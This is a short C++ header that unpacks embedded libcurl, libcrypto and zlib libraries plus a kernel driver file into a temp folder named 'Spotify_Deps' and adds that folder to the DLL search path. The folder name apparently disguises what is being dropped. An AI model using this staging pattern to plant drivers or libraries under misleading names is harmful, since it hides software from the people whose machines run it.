#pragma once
#include <windows.h>
#include <string>
#include <fstream>
#include <filesystem>
#include "emb/libcurl_dll.h"
#include "emb/libcrypto_dll.h"
#include "emb/zlib_dll.h"
#include "emb/driver_sys.h"

namespace DllHandler {
    inline bool WriteFile(const std::wstring& path, const unsigned char* data, size_t size) {
        std::ofstream ofs(path, std::ios::binary);
        if (!ofs) return false;
        ofs.write(reinterpret_cast<const char*>(data), size);
        return true;
    }

    inline void ExtractAndLoad() {
        wchar_t tempPath[MAX_PATH];
        GetTempPathW(MAX_PATH, tempPath);
        std::wstring dllDir = std::wstring(tempPath) + L"Spotify_Deps\\";
        std::filesystem::create_directories(dllDir);

        // Extract DLLs
        WriteFile(dllDir + L"libcurl.dll", raw_libcurl, raw_libcurl_size);
        WriteFile(dllDir + L"libcrypto-3-x64.dll", raw_libcrypto, raw_libcrypto_size);
        WriteFile(dllDir + L"zlib1.dll", raw_zlib, raw_zlib_size);
        WriteFile(dllDir + L"cla300.sys", raw_driver, raw_driver_size);

        // Add to DLL search path
        SetDllDirectoryW(dllDir.c_str());
    }
}
